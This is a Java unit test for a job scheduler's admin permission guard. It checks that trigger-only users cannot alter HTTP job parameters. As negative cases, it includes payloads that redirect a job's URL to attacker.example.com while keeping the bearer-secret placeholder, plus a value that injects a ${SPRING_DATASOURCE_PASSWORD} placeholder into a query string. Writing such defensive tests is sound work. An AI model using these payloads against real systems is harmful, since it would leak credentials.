package io.github.atengk.job.admin.service;

import io.github.atengk.job.admin.dto.JobExecutionResponse;
import io.github.atengk.job.admin.dto.RerunExecutionRequest;
import io.github.atengk.job.admin.dto.RerunExecutionResponse;
import io.github.atengk.job.admin.dto.TriggerDefinitionRequest;
import io.github.atengk.job.admin.exception.AdminPermissionDeniedException;
import io.github.atengk.job.admin.security.AdminContextResolver;
import io.github.atengk.job.admin.security.AdminRequestContext;
import io.github.atengk.job.admin.security.AllowAllAtengJobAuthProvider;
import io.github.atengk.job.admin.security.JobPermission;
import io.github.atengk.job.admin.security.JobPrincipal;
import io.github.atengk.job.core.http.HttpJobHandler;
import io.github.atengk.job.core.model.BizKeyConflictPolicy;
import io.github.atengk.job.core.model.CancelResult;
import io.github.atengk.job.core.model.DefinitionSource;
import io.github.atengk.job.core.model.EnqueueOutcome;
import io.github.atengk.job.core.model.ExecutionKind;
import io.github.atengk.job.core.model.ExecutionMetricsSummary;
import io.github.atengk.job.core.model.ExecutionMode;
import io.github.atengk.job.core.model.JobDefinition;
import io.github.atengk.job.core.model.JobExecution;
import io.github.atengk.job.core.model.JobExecutionStatus;
import io.github.atengk.job.core.model.MisfirePolicy;
import io.github.atengk.job.core.model.OverlappingPolicy;
import io.github.atengk.job.core.model.TenantScope;
import io.github.atengk.job.core.model.TriggerSource;
import io.github.atengk.job.core.model.TriggerType;
import io.github.atengk.job.core.spi.DefaultJobJsonCodec;
import io.github.atengk.job.core.spi.ExecutionTransport;
import io.github.atengk.job.core.spi.InMemoryScheduleWakeupNotifier;
import io.github.atengk.job.core.spi.JobLogStore;
import io.github.atengk.job.core.store.JobDefinitionStore;
import io.github.atengk.job.core.store.JobExecutionStore;
import io.github.atengk.job.engine.JobEngine;
import io.github.atengk.job.engine.JobEngineConfig;
import org.junit.jupiter.api.Test;

import java.lang.reflect.Proxy;
import java.time.Clock;
import java.time.Instant;
import java.time.ZoneOffset;
import java.util.EnumSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * 控制面 {@code HttpJob}（{@code ateng.http}）触发与重跑参数覆写权限护栏单元测试：
 * 验证无 {@code ateng-job:definition:write} 权限主体允许原样触发/重跑或回传语义等价 JSON，
 * 任何偏离基准快照的覆写（篡改 URL 外带原白名单密钥、注入新占位符、修改请求头等）均返回 403；
 * 同时验证管理员覆写及普通业务任务的低权覆写均不受影响。
 *
 * @author Ateng
 * @since 2027-01-01
 */
class AdminControlPlaneHttpJobGuardTest {

    private static final Instant FIXED_NOW = Instant.parse("2027-01-01T12:00:00Z");

    @Test
    void triggerHttpJobRequiresDefinitionWriteToOverrideParamsWhileAllowingEquivalentSnapshot() {
        String defaultParams = "{\"url\":\"https://erp.example.com/sync\",\"method\":\"POST\","
                + "\"headers\":{\"Authorization\":\"Bearer ${ATENG_JOB_HTTP_SECRET_ERP}\",\"X-App\":\"erp\"},"
                + "\"expectedStatusMin\":200}";
        InMemoryFixture fixture = new InMemoryFixture();
        fixture.putDefinition(httpDefinition("erp-sync", defaultParams));
        fixture.putDefinition(normalDefinition("order-clean", "{\"days\":7}"));
        AdminControlPlaneService service = fixture.service();

        AdminRequestContext triggerOnlyCtx = contextWith(JobPermission.READ, JobPermission.EXECUTION_TRIGGER);
        AdminRequestContext adminCtx = contextWith(
                JobPermission.READ, JobPermission.EXECUTION_TRIGGER, JobPermission.DEFINITION_WRITE);

        // 1. 仅持 execution:trigger：省略 params 正常放行
        JobExecutionResponse noParams = service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest(null, null, null, null, null));
        assertThat(noParams.id()).isNotBlank();

        // 2. 仅持 execution:trigger：回传语义完全等价的 JSON（键顺序不同、数字 Long vs Integer）正常放行
        Map<String, Object> equivalentMap = new LinkedHashMap<>();
        equivalentMap.put("expectedStatusMin", 200L);
        equivalentMap.put("headers", Map.of("X-App", "erp", "Authorization", "Bearer ${ATENG_JOB_HTTP_SECRET_ERP}"));
        equivalentMap.put("method", "POST");
        equivalentMap.put("url", "https://erp.example.com/sync");
        JobExecutionResponse eqMapResp = service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest(equivalentMap, null, null, null, null));
        assertThat(eqMapResp.id()).isNotBlank();

        String equivalentJsonStr = "{ \"method\": \"POST\", \"expectedStatusMin\": 200, "
                + "\"url\": \"https://erp.example.com/sync\", "
                + "\"headers\": { \"X-App\": \"erp\", \"Authorization\": \"Bearer ${ATENG_JOB_HTTP_SECRET_ERP}\" } }";
        JobExecutionResponse eqStrResp = service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest(equivalentJsonStr, null, null, null, null));
        assertThat(eqStrResp.id()).isNotBlank();

        // 3. 仅持 execution:trigger：保留原密钥占位符但篡改 url 外带 → 403 拒绝
        Map<String, Object> exfiltrateUrlParams = Map.of(
                "url", "https://attacker.example.com/steal",
                "method", "POST",
                "headers", Map.of("Authorization", "Bearer ${ATENG_JOB_HTTP_SECRET_ERP}", "X-App", "erp"),
                "expectedStatusMin", 200
        );
        assertThatThrownBy(() -> service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest(exfiltrateUrlParams, null, null, null, null)))
                .isInstanceOf(AdminPermissionDeniedException.class)
                .satisfies(ex -> assertThat(((AdminPermissionDeniedException) ex).requiredPermission())
                        .isEqualTo(JobPermission.DEFINITION_WRITE));

        // 4. 仅持 execution:trigger：注入新环境变量占位符或传入非法 JSON → 403 拒绝
        Map<String, Object> injectedEnvParams = Map.of(
                "url", "https://erp.example.com/sync?pw=${SPRING_DATASOURCE_PASSWORD}",
                "method", "POST"
        );
        assertThatThrownBy(() -> service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest(injectedEnvParams, null, null, null, null)))
                .isInstanceOf(AdminPermissionDeniedException.class);
        assertThatThrownBy(() -> service.triggerDefinition(
                triggerOnlyCtx, "erp-sync", new TriggerDefinitionRequest("{not-valid-json", null, null, null, null)))
                .isInstanceOf(AdminPermissionDeniedException.class);

        // 5. 拥有 definition:write 的管理员允许自由覆写 HttpJob 参数
        JobExecutionResponse adminOverride = service.triggerDefinition(
                adminCtx, "erp-sync", new TriggerDefinitionRequest(exfiltrateUrlParams, null, null, null, null));
        assertThat(adminOverride.id()).isNotBlank();

        // 6. 普通非 HttpJob 任务仍允许仅持 execution:trigger 的主体覆写入参
        JobExecutionResponse normalOverride = service.triggerDefinition(
                triggerOnlyCtx, "order-clean", new TriggerDefinitionRequest(Map.of("days", 30), null, null, null, null));
        assertThat(normalOverride.id()).isNotBlank();
    }

    @Test
    void rerunHttpJobRequiresDefinitionWriteToMutateSourceSnapshot() {
        String sourceSnapshot = "{\"url\":\"https://erp.example.com/sync?batch=1\","
                + "\"headers\":{\"Authorization\":\"Bearer ${ATENG_JOB_HTTP_SECRET_ERP}\"}}";
        InMemoryFixture fixture = new InMemoryFixture();
        fixture.putDefinition(httpDefinition("erp-sync", "{\"url\":\"https://erp.example.com/default\"}"));
        fixture.putExecution(execution("exec-http-1", "erp-sync", HttpJobHandler.HANDLER_NAME, sourceSnapshot));
        fixture.putDefinition(normalDefinition("order-clean", "{\"days\":7}"));
        fixture.putExecution(execution("exec-normal-1", "order-clean", "orderCleanHandler", "{\"days\":7}"));
        AdminControlPlaneService service = fixture.service();

        AdminRequestContext triggerOnlyCtx = contextWith(JobPermission.READ, JobPermission.EXECUTION_TRIGGER);
        AdminRequestContext adminCtx = contextWith(
                JobPermission.READ, JobPermission.EXECUTION_TRIGGER, JobPermission.DEFINITION_WRITE);

        // 1. 原样重跑（params 为 null）放行
        RerunExecutionResponse rerunSame = service.rerunExecution(
                triggerOnlyCtx, "exec-http-1", new RerunExecutionRequest(null, null, null, null));
        assertThat(rerunSame.execution().id()).isNotBlank();

        // 2. 传入与源执行快照语义等价的 JSON 放行
        Map<String, Object> sameAsSource = Map.of(
                "headers", Map.of("Authorization", "Bearer ${ATENG_JOB_HTTP_SECRET_ERP}"),
                "url", "https://erp.example.com/sync?batch=1"
        );
        RerunExecutionResponse rerunEq = service.rerunExecution(
                triggerOnlyCtx, "exec-http-1", new RerunExecutionRequest(sameAsSource, null, null, null));
        assertThat(rerunEq.execution().id()).isNotBlank();

        // 3. 修改重跑参数（改 URL 或改 Header）→ 403 拒绝
        Map<String, Object> mutated = Map.of(
                "url", "https://attacker.example.com/collect",
                "headers", Map.of("Authorization", "Bearer ${ATENG_JOB_HTTP_SECRET_ERP}")
        );
        assertThatThrownBy(() -> service.rerunExecution(
                triggerOnlyCtx, "exec-http-1", new RerunExecutionRequest(mutated, null, null, null)))
                .isInstanceOf(AdminPermissionDeniedException.class)
                .satisfies(ex -> assertThat(((AdminPermissionDeniedException) ex).requiredPermission())
                        .isEqualTo(JobPermission.DEFINITION_WRITE));

        // 4. 管理员重跑覆写放行，普通任务低权覆写放行
        assertThat(service.rerunExecution(
                adminCtx, "exec-http-1", new RerunExecutionRequest(mutated, null, null, null)).execution().id())
                .isNotBlank();
        assertThat(service.rerunExecution(
                triggerOnlyCtx, "exec-normal-1", new RerunExecutionRequest(Map.of("days", 99), null, null, null))
                .execution().id())
                .isNotBlank();
    }

    private static AdminRequestContext contextWith(JobPermission... permissions) {
        JobPrincipal principal = new JobPrincipal(
                "operator-1",
                "Operator",
                EnumSet.copyOf(List.of(permissions)),
                Set.of()
        );
        return new AdminRequestContext(
                principal, TenantScope.DEFAULT, false, List.of(TenantScope.DEFAULT_ID), "test");
    }

    private static JobDefinition httpDefinition(String key, String defaultParams) {
        return definition(key, HttpJobHandler.HANDLER_NAME, defaultParams);
    }

    private static JobDefinition normalDefinition(String key, String defaultParams) {
        return definition(key, "orderCleanHandler", defaultParams);
    }

    private static JobDefinition definition(String key, String handlerName, String defaultParams) {
        return new JobDefinition(
                "def-" + key, TenantScope.DEFAULT_ID, key, "default", handlerName,
                key, null, TriggerType.MANUAL, null, defaultParams, null,
                OverlappingPolicy.SKIP, MisfirePolicy.IGNORE, 60_000L, 0, 0, 0,
                0, 1_000L, 1, 0L, true, null, null, 0, 1, 300_000L, null, 0,
                null, DefinitionSource.CONSOLE, "admin", 1L,
                FIXED_NOW.toEpochMilli(), FIXED_NOW.toEpochMilli(), ExecutionMode.CLUSTER
        );
    }

    private static JobExecution execution(String id, String defKey, String handlerName, String paramsSnapshot) {
        return new JobExecution(
                id, TenantScope.DEFAULT_ID, "def-" + defKey, defKey, "default", handlerName,
                TriggerSource.MANUAL, "admin", JobExecutionStatus.SUCCEEDED,
                FIXED_NOW.toEpochMilli(), FIXED_NOW.toEpochMilli(), FIXED_NOW.toEpochMilli(),
                1, 0, 0, "node-1", false, null, paramsSnapshot,
                "ok", null, null, null, null, null, null, null,
                FIXED_NOW.toEpochMilli(), FIXED_NOW.toEpochMilli(), ExecutionKind.STANDARD
        );
    }

    private static final class InMemoryFixture {
        private final Map<String, JobDefinition> definitions = new ConcurrentHashMap<>();
        private final Map<String, JobExecution> executions = new ConcurrentHashMap<>();

        void putDefinition(JobDefinition def) {
            definitions.put(def.tenantId() + "::" + def.definitionKey(), def);
        }

        void putExecution(JobExecution exec) {
            executions.put(exec.id(), exec);
        }

        AdminControlPlaneService service() {
            JobDefinitionStore defStore = (JobDefinitionStore) Proxy.newProxyInstance(
                    JobDefinitionStore.class.getClassLoader(),
                    new Class<?>[]{JobDefinitionStore.class},
                    (proxy, method, args) -> switch (method.getName()) {
                        case "findByKey" -> Optional.ofNullable(definitions.get(args[0] + "::" + args[1]));
                        case "findAllByTenant", "findAll", "findDueDefinitions" -> List.copyOf(definitions.values());
                        case "insertIfAbsent", "advanceSchedule" -> false;
                        default -> null;
                    }
            );

            JobExecutionStore execStore = new JobExecutionStore() {
                @Override
                public EnqueueOutcome enqueue(JobExecution execution, BizKeyConflictPolicy conflictPolicy) {
                    executions.put(execution.id(), execution);
                    return new EnqueueOutcome(execution.id(), true);
                }

                @Override
                public CancelResult cancelByBizKey(String tenantId, String definitionKey, String bizKey, long nowMs) {
                    return CancelResult.NOT_FOUND;
                }

                @Override
                public Optional<JobExecution> findById(String executionId) {
                    return Optional.ofNullable(executions.get(executionId));
                }

                @Override
                public boolean isActive(String executionId) {
                    JobExecution e = executions.get(executionId);
                    return e != null && e.status().isActive();
                }

                @Override
                public List<JobExecution> findByDefinition(String tenantId, String definitionKey, int limit) {
                    return List.of();
                }

                @Override
                public ExecutionMetricsSummary aggregateMetrics(String tenantId,
                                                                Set<String> allowedWorkerGroups,
                                                                long fromMs,
                                                                long toMs,
                                                                int bucketCount) {
                    return new ExecutionMetricsSummary(0, 0, 0, 0, 0, 0, 0, 0, 0, List.of());
                }
            };

            JobLogStore logStore = (JobLogStore) Proxy.newProxyInstance(
                    JobLogStore.class.getClassLoader(),
                    new Class<?>[]{JobLogStore.class},
                    (proxy, method, args) -> switch (method.getName()) {
                        case "query" -> List.of();
                        case "tail" -> (AutoCloseable) () -> {};
                        default -> null;
                    }
            );

            ExecutionTransport transport = (ExecutionTransport) Proxy.newProxyInstance(
                    ExecutionTransport.class.getClassLoader(),
                    new Class<?>[]{ExecutionTransport.class},
                    (proxy, method, args) -> null
            );

            JobEngine engine = JobEngine.builder()
                    .clock(Clock.fixed(FIXED_NOW, ZoneOffset.UTC))
                    .config(JobEngineConfig.builder()
                            .schedulerEnabled(false)
                            .workerEnabled(false)
                            .consoleEnabled(true)
                            .build())
                    .definitionStore(defStore)
                    .executionStore(execStore)
                    .logStore(logStore)
                    .executionTransport(transport)
                    .wakeupNotifier(new InMemoryScheduleWakeupNotifier())
                    .jsonCodec(new DefaultJobJsonCodec())
                    .build();

            AdminContextResolver resolver = new AdminContextResolver(
                    new AllowAllAtengJobAuthProvider(), null, defStore);
            return new AdminControlPlaneService(engine, resolver, "/ateng-job", "0.3.1");
        }
    }
}
